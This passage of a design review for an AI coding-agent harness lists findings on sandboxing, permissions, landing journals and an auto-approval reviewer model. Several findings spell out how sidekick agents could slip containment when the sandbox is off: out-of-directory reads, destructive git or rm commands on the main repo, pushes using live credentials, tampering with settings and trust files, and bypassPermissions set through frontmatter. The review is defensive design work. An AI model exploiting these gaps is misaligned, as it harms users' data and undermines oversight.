**Problem:** M2 holds the journal, but M1 needs it. M1's state machine says 'Reconcile from the journal' (line 373), landing is 'journalled as intent, then done' (line 385), and line 489 promises a journalled landing with revert, in a section that says everything ships in M1. M0 and M1 list only the session store. A crash mid-landing in M1 has no intent record, so it can apply a landing twice or lose it, and revert has nothing to work from.

**Fix proposed:** Add an append-only merge and landing journal to M1's Adds, and limit M2's entry to extending it for the run record.

**Second reviewer:** To minor. Line 485's "All of them ship in the first public release, M1", line 489's "Every landing is journalled", line 497's "The session store and journal carry a schema version" and line 385's "Landing is journalled as intent" already commit M1 to a landing journal, and line 158 gives an "append-only log". So "has no intent record" does not follow; only line 577's "run record and journal" wording is inconsistent.

**Problem with the fix:** The fix is sound and only rewords the rollout table.

## M16: major, CONFIRMED

**Text:** Rewinding cancels dependent tasks explicitly and writes a superseding plan entry.

**Problem:** The checkpoint 'spans the conversation, integration tip and plan version' but not the working tree. The gap demoted rewind because 'nothing reaches the user's tree until landing', and the new design makes that false: attended lead edits and each merge are in the tree at once. Rewind would move the tip and leave the tree unchanged, losing the gap's 'lead edits' and 'landing' scope.

**Fix proposed:** Add working-tree state and landings to the checkpoint: rewinding reverts landings since that prompt through the landing revert and restores lead edits, stopping at Tree moved rather than overwriting user changes.

**Second reviewer:** Line 503's "spans the conversation, integration tip and plan version" omits the tree, though the gap's premise ("nothing reaches the user's tree until landing") is now false given line 489's "the lead edits the working tree directly, and each merge lands automatically". Line 288's "Same slash commands" also implies restoring code.

**Problem with the fix:** Restoring lead edits needs a tree capture per user prompt, but line 324 snapshots only before a delegation, and Bash-made edits and user edits are hard to separate. The checkpoint must add a per-prompt snapshot, without touching the index, for "restore lead edits" to be buildable. It also depends on m2's revert touching the tip.

## M17: major, DOWNGRADED

**Text:** provider-limit waits

**Problem:** Line 485 says all of these ship in M1, including 'a limit with a reset waits for it' and lead-outage pausing (line 492), and the state table has Waiting and Paused rows. Yet M2 holds 'provider-limit waits' and 'run and item states', and M1's Adds name no pause or wait; M0 has only 'provider error classes'. Gap item 5 therefore has no M1 place, and it is scheduled twice for waits. An M1 attended session has no run to Pause.

**Fix proposed:** Add 'lead-outage pause and provider-limit waits for a session' to M1's Adds, and reword M2's entry to 'persisted waits for daemon runs'.

**Second reviewer:** To minor. Line 485's "All of them ship in the first public release, M1", line 492's "a limit with a reset waits for it" and M1's "task contract and state machine" (rows 367 and 377) already place this in M1. M2's "provider-limit waits" can fairly be read as line 446's "persisted retry time". What survives is the wording and that row 377's "the run is Paused" names a run in a milestone that has no run record.

**Problem with the fix:** The fix is sound and only rewords the rollout table.

## M18: major, DOWNGRADED

**Text:** A named opt-in mode treats an outer container as the boundary.

**Problem:** This contradicts line 249's 'No sandbox on a platform means no delegation or unattended runs there' and line 272, with no stated exception. M1's Adds omit both this mode and the 'delegation off because X' message, though the gap puts both in M1. Line 310's .fusor settings layer does not exclude it, and line 280's ban on repo keys covers only sandbox.*, so a repo could turn it on. It also does not say what still applies, such as the proxy or scrubbed environment, or whether unattended runs are allowed.

**Fix proposed:** State that the mode is settable only by user-level setting or flag, keeps the environment scrub and harness git rules, is an explicit exception in line 249, and is listed in M1 with the delegation-off message.

**Second reviewer:** To minor. Line 491's "A named opt-in mode" is a specific exception to line 249, not a real contradiction. The repo-enable scenario depends on a key outside line 280's "any sandbox.* key" and also goes against ADR-002's "Only a user can". Line 485's "All of them ship" covers the M1 omission. What survives is that it never says which controls remain or whether unattended runs are allowed.

**Problem with the fix:** The fix leaves the unattended question open, though the finding raises it, and line 569's "no sandbox means no unattended run" needs the same exception or an explicit no. It also omits that line 253's secret-path read denial and line 250's network enforcement rely on the sandbox, so "keeps the scrub and git rules" is not the full list of what is lost.

## M19: major, DOWNGRADED

**Text:** Placeholder credentials in the sandbox are swapped at the proxy

**Problem:** Line 490 fixes the proxy as hostname-only, 'without inspecting TLS'. A proxy cannot replace a credential inside an HTTPS request without terminating TLS, so the v1 row cannot be built on the M1 proxy. It needs a per-session CA trusted in the sandbox, which also changes the M0 spike and M1's proxy design.

**Fix proposed:** Have line 490 say TLS is untouched except on hosts with a brokered credential, where a per-session CA trusted only in the sandbox terminates it, and add that CA to the M0 proxy spike.

**Second reviewer:** To minor. The conflict is real: line 490's "without inspecting TLS" versus line 506's "swapped at the proxy". But line 506 is a v1 addition, and terminating TLS on brokered hosts only is additive to a hostname proxy, so the claim that it changes M1's proxy design is overstated.

**Problem with the fix:** Putting the CA in the M0 spike is earlier than needed; a design note suffices until v1. The per-session CA also needs tool-specific variables such as NODE_EXTRA_CA_CERTS and REQUESTS_CA_BUNDLE, which line 252's environment allowlist must admit, and its key must stay outside the sandbox.

## M20: major, DOWNGRADED

**Text:** records the approved ones in .fusor/ as the repo's standard gates

**Problem:** The gap said 'as hash-trusted', and that was lost. Line 246 exempts anything from 'the repo's standard gates' from user approval, so a cloned repo's or a teammate's committed .fusor/ can set those commands with no approval, while line 255's hash-trust list names only hooks, MCP definitions and profiles. Without a sandbox they reach 'normal permission prompts' with an implied blessing. The doc also does not say init must run after the trust gate, though it reads repo files (line 255: nothing loads before trust).

**Fix proposed:** Write 'as hash-trusted standard gates, each new hash needing user approval', add gates and setup commands to line 255, and state fusor init requires directory trust first.

**Second reviewer:** To minor. The loss from the gap is real (line 255 lists only "Hooks, MCP definitions and profiles"), but impact is bounded: gates run in the sandbox per line 249's "Covers sidekicks, gates", or "under normal permission prompts" without one, and the directory is already trusted. The init claim is refuted by line 255's "Fusor loads nothing from the repo... and runs no tooling", which already covers init.

**Problem with the fix:** The fix is consistent with line 488. A new-hash approval needs defined behaviour unattended (it parks, per line 368) and for -p (denied, per line 243). The init sentence is harmless but redundant.

## m1: minor, CONFIRMED

**Text:** A scanner checks every outbound payload and persisted artifact

**Problem:** With a proxy that does not inspect TLS, sidekick traffic to allowlisted hosts is never scanned, so 'every outbound payload' cannot be built. Anyone relying on it would overrate an approved host.

**Fix proposed:** Limit the claim to harness-originated payloads (model, http hook, fetch, telemetry), and state that proxied traffic is limited by host only.

**Second reviewer:** Line 253's "A scanner checks every outbound payload" cannot apply to sidekick traffic under line 490's "checks each connection's hostname... without inspecting TLS".

**Problem with the fix:** None. It stays compatible with line 298's http-hook scanning.

## m2: minor, CONFIRMED

**Text:** Every landing is journalled, with a one-command revert.

**Problem:** Nothing says a revert also changes the integration tip. The reverted code stays there, so later merged-tree gates and rebases use code the user rejected, and the next snapshot conflicts with it.

**Fix proposed:** Have revert also write a superseding revert commit and plan entry on the integration tip.

**Second reviewer:** Line 489's "Every landing is journalled, with a one-command revert" mentions only the landing, and line 331's "rebases onto the integration tip" would keep building on the reverted code.

**Problem with the fix:** None, though the plan entry should also follow line 210's append-only "supersedes" form. A task in flight on the reverted code then falls under row 355 or 362, which should be checked.

## m3: minor, CONFIRMED

**Text:** The integration tip is available as a read-only checkout, so a user can run it before landing

**Problem:** A read-only checkout with no setup output cannot run most projects, since builds write and dependencies are absent. Attended, there is no 'before landing' for a clean merge. It would also be unsandboxed sidekick code, unlike everything else pre-landing, and the doc does not flag that.

**Fix proposed:** Offer it for unattended runs and held merges only, and either build it with a setup snapshot in a sandboxed `fusor` run command or call it view-only.

**Second reviewer:** Line 489's "read-only checkout, so a user can run it before landing" conflicts with the same row's "each merge lands automatically" for attended clean merges. A read-only checkout gets none of line 488's setup output, and no sandbox covers it.

**Problem with the fix:** A new sandboxed run command is scope growth and is easily confused with line 450's `fusor runs`. The view-only alternative is the safer default. Running a dev server in the sandbox would also need network and port rules.

## m4: minor, CONFIRMED

**Text:** Both are off for sidekicks unless the brief grants them

**Problem:** The lead writes the brief, and line 246 says the lead can 'never widen' capabilities; ADR-002 says the same. Only line 173's session grant ceiling makes this legal, and the doc never says web can be in it. It also does not say where a sidekick's WebFetch runs: if it runs in the parent like the lead's, it bypasses the proxy allowlist.

**Fix proposed:** Write 'off for sidekicks unless the user's session grant includes them and the brief keeps them; sidekick fetches go through the proxy allowlist'.

**Second reviewer:** Line 495's "unless the brief grants them" reads against line 173's "narrows the session grant, never widens" unless web is in the grant, and line 495's "WebFetch runs locally for the lead" leaves the sidekick's location unstated.

**Problem with the fix:** The fix covers fetches only. A sidekick's WebSearch through provider-native search goes via the parent, not the proxy, so it needs its own data-destination and grant wording under line 257.

## m5: minor, CONFIRMED

**Text:** Each task then gets a copy-on-write snapshot and its own writable build cache.

**Problem:** Two gaps. ext4, the Ubuntu default, has no reflink, and an overlay needs user namespaces that the matrix already treats as uncertain (judgement, not tested), yet no fallback or spike question exists. A task's build cache also starts cold unless seeded, and line 249 permits writes only in the task directory, which the row does not confirm.

**Fix proposed:** Put the build cache inside the task directory, seeded from the setup snapshot, and add 'copy-on-write mechanism and full-copy fallback per filesystem' to the M0 setup spike and matrix.

**Second reviewer:** Line 488's "copy-on-write snapshot" appears nowhere else in the doc, and line 249's "Writes go only to the task directory" is not reconciled with "its own writable build cache". M0 does list a "task setup" spike, but no fallback question is stated.

**Problem with the fix:** Keep this cache out of gates, per M10. A full-copy fallback must count toward line 453's disk ceiling.

## m6: minor, CONFIRMED

**Text:** Writes go only to the task directory

**Problem:** The unattended lead's 'own checkout of the integration branch' is not a task directory, and line 294 runs its hook events in 'that task's sandbox', which does not exist for it. Setup is also promised to 'each task', so this checkout, and its Takeover gates, have no dependencies.

**Fix proposed:** State that the unattended lead's checkout is a sandboxed task directory with its own setup snapshot.

**Second reviewer:** Line 379's "its own checkout of the integration branch" is not a task, while line 249's "Writes go only to the task directory" and line 294's "that task's sandbox" assume one.

**Problem with the fix:** None. It depends on M12's setup rows also covering this checkout, because it never passes through Queued.

## m7: minor, CONFIRMED

**Text:** Lead-only Fusor completes the sample set end to end, with costs logged

**Problem:** M0's Adds hold the sandbox, proxy, setup and git layout spikes and the support matrix, but its done-when never tests them, so M0 can close with M1's key decisions unanswered. M1's Ubuntu and container behaviour depends on them.

**Fix proposed:** Append 'and each spike has a recorded decision, with the support matrix published' to M0's done-when.

**Second reviewer:** Line 575's done-when, "Lead-only Fusor completes the sample set end to end, with costs logged", tests no spike, though line 491 says "M0 publishes a support matrix" and line 620 lists the spike separately.

**Problem with the fix:** None. It does not add a savings gate.

## m8: minor, CONFIRMED

**Text:** A fake-model multi-day run finishes by itself through a kill in every state

**Problem:** M2's Adds omit what this needs: task-directory checkpoints, smoke test and leases (line 448), and the unattended lead checkout (line 489). Disk ceiling and the long-run quality rules (lines 452-453) are also unnamed, so they have no milestone.

**Fix proposed:** Add 'task checkpoints and leases, unattended lead checkout, fleet limits and long-run quality rules' to M2's Adds.

**Second reviewer:** Line 577's Adds name none of line 448's "checkpoints each task directory" or "task leases", line 452's quality rules or line 453's "disk ceiling", though line 433's section is promised by v1 (line 614).

**Problem with the fix:** None. Line 485 places the unattended lead checkout under M1's table even though unattended runs start in M2, so say explicitly which milestone owns it.

## m9: minor, CONFIRMED

**Text:** the landing flow;

**Problem:** M1's Adds list landing twice, as 'the landing flow' and 'landing with conflict handling and revert', which invites two work items for one flow. M1's done-when tests neither, though the gap calls overwriting user work the worst daily failure.

**Fix proposed:** Delete 'the landing flow;' and add 'A landing onto a moved tree conflicts safely and reverts with one command' to M1's done-when.

**Second reviewer:** Line 576 lists both "the landing flow;" and "landing with conflict handling and revert", and its done-when has no landing test.

**Problem with the fix:** None.

## m10: minor, CONFIRMED

**Text:** Landing can create commits or a PR in the user's own git context and identity

**Problem:** The gap's 'CI-failure loop' was lost. The route from 'CI red' to 'review comment addressed' still has no owner, which is the reason the gap gave for this item.

**Fix proposed:** Add one sentence: a CI failure or review comment on Fusor's PR returns as a new plan step on that branch, with its text in the untrusted envelope.

**Second reviewer:** Line 505 has "A run can start from a PR" and a reference Action, but nothing routes a red CI or review comment back, which is the gap's "'CI red' to 'review comment addressed' has no owner". The gap's own suggestion also omitted it, so this is a gap in both documents rather than a pure loss.

**Problem with the fix:** "Returns as a new plan step" must not let untrusted comment text create plan items directly. Line 233's single plan owner and line 318's model mean it should arrive as an enveloped event that the lead turns into a step, and after a finished run this needs a sign-off rule (line 440). It also needs a named detector, such as polling, since nothing watches PRs.

## m11: minor, CONFIRMED

**Text:** Edit failure rates per model are logged from M1

**Problem:** The gap's condition was lost: per-model edit tools matter in M1 if the default sidekick is a GPT model, and it said 'Decide when choosing the default pairing'. The doc never names the default pairing, though M1, the sample test and fusor setup depend on it; line 257 defaults to same-vendor while the only published result is Opus plus Luna. A Luna default would pull this row into M1.

**Fix proposed:** Add an open question naming the default pairing before M1, stating that a cross-vendor default moves the wire-tool split into M1.

**Second reviewer:** Line 496's "a labelled default pairing" and line 541's "the default pairing" are never named, line 257 "defaults to same-vendor or local sidekicks" while line 20's published result is Opus plus Luna, and the open list at lines 618-627 omits it, though the gap says "Decide when choosing the default pairing".

**Problem with the fix:** None. Choosing a cross-vendor default also conflicts with line 257's same-vendor default, so the open question should cover that too.

## m12: minor, CONFIRMED

**Text:** A spend cap, exhausted credits, an auth failure or a retired model pauses the run and is never retried.

**Problem:** The gap's detail was lost: a user-set spend limit returns HTTP 400 invalid_request_error, not the 429. A classifier built from this row treats it as a bad request and sends it back as a request error rather than pausing.

**Fix proposed:** Name both signals in the M0 error classes: 429 enforced_spend_limit_reached and the 400 user-set spend limit.

**Second reviewer:** Line 492's "A spend cap... pauses the run and is never retried" does not carry the gap's "a user-set spend limit returns a different error, HTTP 400". Line 485 links the gap as evidence, which softens this but does not remove it.

**Problem with the fix:** None, but label them as Anthropic-specific signals in M0's per-provider classes, since line 159 covers several providers.

## m13: minor, CONFIRMED

**Text:** Reloaded from disk | System prompt, root CLAUDE.md, unscoped rules, the plan and task states

**Problem:** The new AGENTS.md support was not carried here or into 'Path-scoped rules and nested CLAUDE.md' (line 421). After compaction, a repo standardised on AGENTS.md loses its instructions in the lead while its sidekicks keep them.

**Fix proposed:** Replace 'root CLAUDE.md' and 'nested CLAUDE.md' in the compaction table with 'root instruction files' and 'nested instruction files'.

**Second reviewer:** Line 417's "root CLAUDE.md" and line 421's "nested CLAUDE.md" exclude AGENTS.md, so line 422's "Everything else" summarizes it, while line 494 gives sidekicks "root instruction files".

**Problem with the fix:** None. Keep line 493's order, with CLAUDE.md first at each level.


# Third review: optional sandbox

Independent check after the sandbox became optional and off by default, treating that decision as settled. 25 findings: 15 confirmed, 9 downgraded and 1 refuted. Fixes were applied at revision 281 and have not been reviewed again. Line numbers refer to the doc as reviewed.

## F01: major, CONFIRMED

**Text:** | Escalate | Any other command.

**Problem:** With the sandbox off there is no baseline of safe commands. Every ls, rg or git log, and every scoped test such as cargo test foo, escalates, because hash trust covers only the exact standard gate while the doc says 'Sidekicks and per-attempt gates run fast, scoped commands.' A 42-turn sidekick attempt on a fresh repo either prompts the user constantly or parks or denies on its first command, so 'Delegation and unattended runs work with or without a sandbox' does not hold in practice. A fresh install has no allow rules to soften this.

**Fix proposed:** Ship a built-in allow set of parsed read-only commands, valid only inside the task directory, and have fusor init approve gate command prefixes as rules so scoped variants match.

**Second reviewer:** Narrowed but holds. 'Reads' are Allowed and 'Sidekicks get a read-only git tool', so Read, Grep, Glob and git log have tool routes, and 'every ls, rg or git log' is overstated. A scoped test still escalates, because line 245 says 'Any other command' and only an 'allow rule or hash-trusted gate' is exempt. Routing rules delegate 'running and fixing builds and lint', so the core loop hits this. Existing ~/.claude rules soften it; a fresh install has none.

**Problem with the fix:** No settled decision broken. The built-in allow set must sit below user deny and ask rules, to keep 'deny then ask then allow'.

## F02: major, DOWNGRADED

**Text:** A Yes issues a one-shot grant for that action and task attempt

**Problem:** An unattended, non-auto run with the sandbox off parks a task on every unlisted command, and each Yes clears exactly one command. The next build variant parks it again, with cold caches and a notification each time. -p denies them all. A multi-hour run without auto therefore needs a person per command, which conflicts with the required long unattended runs.

**Fix proposed:** Add run-scoped command rules to plan sign-off, and give the review queue a named lasting-rule choice alongside the one-shot Yes.

**Second reviewer:** Major to minor. The conflict with long runs does not hold: 'Daemon runs follow auto or park' and 'auto for approving actions' are the stated route, and user allow rules, which auto is the only mode to prune, can be set before a non-auto run. What remains is friction: 'A Yes issues a one-shot grant' is the only defined queue answer, so an unlisted command in a non-auto run costs one approval each.

## F03: major, CONFIRMED

**Text:** Grant scope: a lasting grant from a sidekick's prompt applies to that task unless the user widens it.

**Problem:** With the sandbox off, N parallel sidekicks each ask for the same cargo test, one at a time, and the same happens for every new task. Nothing merges identical pending requests. A sidekick waiting on an attended prompt is still Running, and 'Clocks: step clocks stop while Waiting or Parked.' does not cover that, so a user away from the terminal burns the step's wall clock until the task ends with budget exhausted.

**Fix proposed:** Merge identical pending commands into one prompt across tasks, offer 'all tasks this session' as a choice, and stop the step clock while a prompt is pending.

**Second reviewer:** Narrowed. The clock gap holds: 'step clocks stop while Waiting or Parked' omits a pending attended prompt. Merging is absent; the doc only says 'oldest first with a count'. Three corrections: parallel sidekicks are M2 and M1 only repeats across tasks; 'unless the user widens it' already implies widening, though the Choices list names no such option; and wall-clock expiry goes to 'Lead decision' and 'keeps partial work', so the task does not end.

## F04: major, CONFIRMED

**Text:** Reads and task-directory edits, plus commands covered by an allow rule or hash-trusted gate.

**Problem:** The limits on where a sidekick reads and writes exist only in the sandbox row. With it off, Reads have no path scope, so a sidekick can read ~/other-project with no prompt and send it to the sidekick provider. An Edit outside the task directory fits no class. User allow rules written for the lead (Bash(git:*), Bash(rm:*)) match in sidekicks without regard to paths, so git -C ~/repo stash clear or rm on the main repo runs silently. Nothing states how sidekicks are kept in their task directory.

**Fix proposed:** Enforce paths in the policy regardless of sandbox: tool reads and writes outside the task directory and toolchains escalate, and an allow rule matches a sidekick command only if the parser resolves its cwd and path arguments inside the task directory.

**Second reviewer:** 'Reads are limited to the task directory, toolchains and a read-only dependency cache' sits only in the Sandbox row after 'When on'. Allowed says just 'Reads', Escalate says 'Any other command', so an out-of-directory Edit fits no class, and TaskBrief.files is 'starting points, not a fence'. Only secret paths and .fusorignore limit reads with the sandbox off.

**Problem with the fix:** No settled decision broken: this is a policy check, not the OS sandbox. Keep it to sidekicks and gates, with the attended lead unchanged, so native config behaviour stays.

## F05: major, DOWNGRADED

**Text:** No working model can widen the policy or the sandbox, and that includes the lead.

**Problem:** This is stated as always true, but with the sandbox off any allowed command runs under the same UID as the harness and can edit ~/.claude/settings.json, the ~/.fusor trust store, the journal and session store (0600 does not help within one UID) and task results. That undercuts 'the runtime writes everything the gates and review depend on' and hash trust. Run pinning covers only the permission profile; the trust store and journal have no tamper check.

**Fix proposed:** Add tool-layer and parser denies on ~/.fusor, ~/.claude and the main repo's .git, check policy and trust files against start-of-session hashes and park on a mismatch, and reword the claim as 'no model can widen it through a tool; with the sandbox off a child process is detected, not prevented'.

**Second reviewer:** Major to minor. Most of this is the stated trade-off: 'those do not contain a determined or injected process', and a process with the user's rights gains little from also editing settings. Runs are partly covered by 'The permission profile is pinned at run start'. What remains is that 'No working model can widen the policy' is too absolute against that text, and the ~/.fusor trust store has no integrity check, so tampering would outlast the session.

**Problem with the fix:** A flat deny on ~/.claude and the main repo's .git breaks the attended lead: the doc says 'the user can use git there under normal prompts', and users ask the lead to edit their own config. Limit the deny to sidekicks and gates, and to writes. A start-of-session hash that parks on mismatch would also fire on the user's own settings edits, so it needs a way to acknowledge them.

## F06: major, CONFIRMED

**Text:** Modes: permissionMode changes prompting only, and never widens a sandbox that is on.

**Problem:** The doc also says 'With the sandbox off, a prompt decides whether a command runs', so changing prompting is the widening. A subagent's frontmatter, or an Agent call by the lead, setting bypassPermissions removes the only check on that sidekick, contradicting 'The lead can narrow a sidekick's capabilities, never widen them'. The repo settings limit ('Repo settings cannot set endpoints, env key helpers or any sandbox.* key') also leaves permissions.defaultMode open to a repo, and broad repo allow rules are dropped only in auto.

**Fix proposed:** For sidekicks, unattended runs and repo-scope settings, modes may only tighten; permission-loosening modes and broad allow rules take effect only from user-scope settings or a user flag.

**Second reviewer:** 'permissionMode changes prompting only, and never widens a sandbox that is on' limits only the sandbox-on case, while 'With the sandbox off, a prompt decides whether a command runs'. Hooks lose setMode for sidekicks, but frontmatter has no matching rule. 'under the permission flow' does not say the mode cannot change that flow. Repo settings bar only 'endpoints, env key helpers or any sandbox.* key'. Whether an Agent call can set a mode is unstated, so that vector is less certain than the frontmatter one.

**Problem with the fix:** Partly conflicts with settled native config reading. Honouring broad allow rules only from user scope would drop repo .claude/settings.json rules in attended lead sessions, against 'with the same merge rules'. Apply the broad-rule limit only to sidekicks and unattended runs, leave attended lead rules as documented, and restrict repo scope on loosening modes only.

## F07: major, DOWNGRADED

**Text:** Each task gets its own clone with no remote, not a linked worktree, so a hook, config change or stash clear cannot reach the main repo, and there is nothing to push to.

**Problem:** With the sandbox off this is false as stated: a child can write ~/repo/.git/hooks by absolute path, and git push <url> works using the user's global config and credential helper. The doc also never says gate and integration checkouts are clones, nor where the integration branch and the merge-queue rebase live (step 1 only 'creates the integration branch'). If those are linked worktrees or sit in the user's .git, merged-tree gates with the user's rights run on the exact hook and fsmonitor path ADR-002 reproduced.

**Fix proposed:** Keep the integration branch in a harness-owned bare repo under ~/.fusor, make gate and integration checkouts no-remote clones of it, have the harness import each patch and rebase only there, touch the user's repo only at landing, and reword the claim to say direct path access is not stopped with the sandbox off.

**Second reviewer:** Major to minor. The hook and fsmonitor scenario is largely answered: 'For sidekicks, gates and integration checkouts, the harness writes the git state that counts, with hooks off and system, global and repo config ignored'. Direct path access with the sandbox off is the stated trade-off ('do not contain'). What remains: 'cannot reach the main repo' and 'nothing to push to' need rewording, and only 'Each task' is promised a clone, so where gate checkouts and the integration branch live is still unstated.

**Problem with the fix:** No settled decision broken. A bare repo plus a clone per gate adds cost on large repos, so include it in the M0 clone spike.

## F08: major, DOWNGRADED

**Text:** With the sandbox on, the environment is allowlisted and holds no remote credentials.

**Problem:** With the sandbox off, sidekicks and gates keep SSH_AUTH_SOCK, GIT_ASKPASS, AWS_PROFILE and KUBECONFIG, none of them secret-named. The Denied row ('Never runs from a sidekick, or from the lead in an unattended run') still reads as absolute, yet the parser only sees the top-level command: an allow-ruled make deploy, or a script containing git push, runs with live credentials. It also means a real deploy or push from a task, which sidekicks and gates never legitimately need.

**Fix proposed:** Always strip remote-credential variables from sidekick and gate children and point their git at empty global and system config, whether or not the sandbox is on, and state that Denied binds parsed commands only.

**Second reviewer:** Major to minor. Credential reach is the stated trade-off: 'unreviewed code and gates can reach home, credentials and the network'. It is a design choice, not a defect. What remains is wording: 'Never runs from a sidekick' should say it binds parsed commands, since an allow-ruled make deploy is not seen as a deploy.

**Problem with the fix:** Always stripping SSH_AUTH_SOCK and global git config cuts against the owner's maximize-functionality goal: private git dependencies, signed test fixtures and tests that use the user's git identity can fail. If adopted, make it a default with a user-level passthrough list, and leave setup out of it.

## F09: major, DOWNGRADED

**Text:** Executable config also needs user approval.

**Problem:** The timing is unset, and with the sandbox off the order decides whether the approval means anything. A sidekick edits a build script, then an allow-ruled npm test or the step 6 gate runs it with the user's rights before step 7 review. Likewise 'Setup is keyed by its commands and declared input files such as lockfiles, and re-runs when that hash changes, including for a merged tree.' re-runs install scripts from a sidekick-authored lockfile with the network open, and 'Lockfiles are regenerated' does the same. The doc does not say whether a lockfile-driven key change needs approval, because trust hashes cover 'setup commands' only.

**Fix proposed:** With the sandbox off, a task diff that changes executable config or a declared setup input needs user or reviewer approval before any allow rule, gate, lockfile regeneration or setup run executes it; unattended it parks.

**Second reviewer:** Major to minor. The build-script path is the stated trade-off: 'sidekick-written code and gates run with the user's rights before any review', and an edited source file executes under npm test just as a build script does. The lockfile claim is partly answered by 'Any acceptance command, URL or new dependency ... needs user approval'. What remains is timing: 'Setup ... re-runs when that hash changes' does not say that approval comes before the install runs.

**Problem with the fix:** The fix as written cuts against long unattended runs and the delegated work of 'running and fixing builds and lint': each task touching a Makefile or package.json would stop before its own test run, and park when unattended. It also adds little, because plain source edits run the same way. Narrow it to one rule: a new dependency or changed setup input needs approval before setup runs.

## F10: major, DOWNGRADED

**Text:** They never use a cache a sidekick could write

**Problem:** This, 'Tasks share no writable infrastructure', 'Setup writes to its snapshot directory, including redirected package caches.' and 'the read-only dependency cache' all hold only inside the sandbox. With it off, a sidekick can write the setup snapshot and the shared cache, so a later gate runs over tampered inputs. npm, cargo and pip default to ~/.npm, ~/.cargo and ~/.cache, and tasks share /tmp, which brings cross-task lock contention and a message channel between sidekicks. Copying the snapshot for each gate does not help if the source was modified.

**Fix proposed:** Always set per-task TMPDIR, XDG_CACHE_HOME and package-cache variables, make the snapshot and dependency cache read-only by file mode, verify a checksum manifest before each gate copy, rebuild on mismatch, and reword these rules as best effort with the sandbox off.

**Second reviewer:** Major to minor. Tampering with the snapshot by absolute path is the stated trade-off ('do not contain a determined or injected process'). Non-adversarial leakage is partly addressed by 'redirected package caches' and 'a writable build cache seeded inside its task directory'. What remains: the doc never mentions TMPDIR or XDG (grep finds none) or redirection for sidekick children, so 'Tasks share no writable infrastructure' and 'never use a cache a sidekick could write' are overclaims with the sandbox off. The practical harm from honest processes is contention, and it mainly arrives with M2 parallelism.

**Problem with the fix:** No settled decision broken. A checksum manifest before every gate copy gives up the speed of copy-on-write on large dependency trees, and file modes do not stop a same-UID chmod. The per-task environment redirection and the rewording are the worthwhile parts.

## F11: major, CONFIRMED

**Text:** Writes go only to the task directory, and the process tree is killed at task end.

**Problem:** Process cleanup appears only among the rules that apply when the sandbox is on, so with it off nothing requires killing a task's processes at task end. Dev servers and test daemons started by sidekicks and gates outlive their tasks and hold ports and CPU, and they pile up over a multi-day run. The Restart rule, 'kill leftover process trees', needs tracking that an ordinary spawn does not provide against setsid or double-fork.

**Fix proposed:** Make process tracking and kill-at-task-end an always-on harness rule, using a process group or session plus a cgroup on Linux, with leftovers recorded in the journal; do not make it depend on the sandbox.

**Second reviewer:** 'the process tree is killed at task end' appears only in the Sandbox row after 'When on'. The unconditional rules cover other moments: 'Cancel kills subprocesses' and 'kill leftover process trees' at Restart. The normal end of a task with the sandbox off has no rule, and that is the default path. The fix is a one-line rule, and the Cancel and Restart rules show the tracking was intended.

**Problem with the fix:** No settled decision broken. Linux cgroups do not exist on macOS, and rootless setups may lack them, so state the macOS fallback and that a daemonized escapee is best effort.

## F12: major, CONFIRMED

**Text:** With the sandbox off, the reviewer checks every command the rules do not allow.

**Problem:** The reviewer's narrow question (one host or path) has become judging every command, but its input excludes the very thing it needs: it sees 'not tool output or summaries' and no file content. It judges ./run.sh or make check blind, and auto also drops the broad allow rules, so traffic rises further. Failing closed gives 3 denials in a row and a parked task, while approving blind makes it no check at all. The 3 and 20 denial limits were sized for rare sandbox-leaving actions, each command costs a model call, and no default reviewer model is named although the doc calls it 'the main check'.

**Fix proposed:** Give the reviewer harness-computed facts (cwd, resolved paths, the task's plan step, whether the executed file changed in this task), skip the built-in safe set, reuse decisions per task, re-tune the denial limits for this volume, and name a default reviewer in the default pairing.

**Second reviewer:** 'With the sandbox off, the reviewer checks every command the rules do not allow', yet it sees only 'the planned action plus human-typed messages and the signed-off plan from the journal, not tool output or summaries', and auto drops 'broad user' rules. The denial limits of '3 in a row or 20 in total' are unchanged. 'The reviewer and verifier models are profile settings' is the only model statement, and no default is named, despite 'the reviewer is the main check'.

**Problem with the fix:** Naming a reviewer 'in the default pairing' must not alter the settled Opus 5.5 plus GPT-6 Luna pairing; set it as a separate profile field. Facts given to the reviewer must be harness-computed, never model-authored, to keep the exclusion of tool output.

## F13: major, CONFIRMED

**Text:** Query tasks have no worktree, gates or merge.

**Problem:** With no clone and the sandbox off, a Query sidekick's reads and any commands fall on the user's live tree. That brings hooks and config into play, and it breaks citation checks 'at base_sha' once the tree moves. Subagent mapping also has a hole: 'Write tools become Edit tasks, using the repo's standard gates as acceptance.' and read-only lists become Query, but a typical plugin reviewer with Bash and no Write fits neither, and with the sandbox off Bash is a write tool. M1's done-when requires a real implementer-and-reviewer flow to run.

**Fix proposed:** Give Query tasks a harness-made read-only checkout at base_sha as their cwd, and classify Bash-bearing subagents without write tools explicitly, for example as Query with commands under the permission flow and cwd in that checkout.

**Second reviewer:** 'Query tasks have no worktree' collides with 'Each task gets its own clone', and with citations checked 'at base_sha', so a Query task's cwd is undefined. The mapping only covers 'Read-only tool lists' and 'Write tools', so Bash without Write fits neither, and the M1 done-when requires 'A real plugin's implementer-and-reviewer subagent flow'. One correction: the live-tree outcome is one possible reading, not something the doc states.

**Problem with the fix:** No settled decision broken. A reviewer subagent needs to see the implementer's merged work, so its checkout must be at the current integration tip or the task's envelope base, not a session-start base. 'read-only' is also not enforced against a same-UID Bash child with the sandbox off.

## F14: major, CONFIRMED

**Text:** When on, it covers sidekicks, gates and any command on a sidekick-authored tree, including the lead's during takeover.

**Problem:** Coverage conflicts with 'Its commands run unsandboxed unless the user turns the sandbox on.' and with the ADR's 'across the lead'. The row implies the attended lead on the working tree stays uncovered, and it defines no write root for a lead that has no task directory. 'What approval does' is also silent on this case. Either attended landed code runs outside the sandbox while the status line says it is on, or the sandbox has no defined scope for the attended lead.

**Fix proposed:** State that with the sandbox on the attended lead's commands run inside it, with the working tree as the write root and an approval that widens by one named host or path, or else have the status line say 'sidekicks only'.

**Second reviewer:** 'When on, it covers sidekicks, gates and any command on a sidekick-authored tree' omits the attended lead on the working tree, while 'Its commands run unsandboxed unless the user turns the sandbox on' and 'across the lead' include it. 'What approval does' covers only sandbox off, or on with a sidekick-authored tree or unattended run. Reads and writes are defined only by 'the task directory', which an attended lead does not have.

## F15: major, CONFIRMED

**Text:** permission policy and auto reviewer

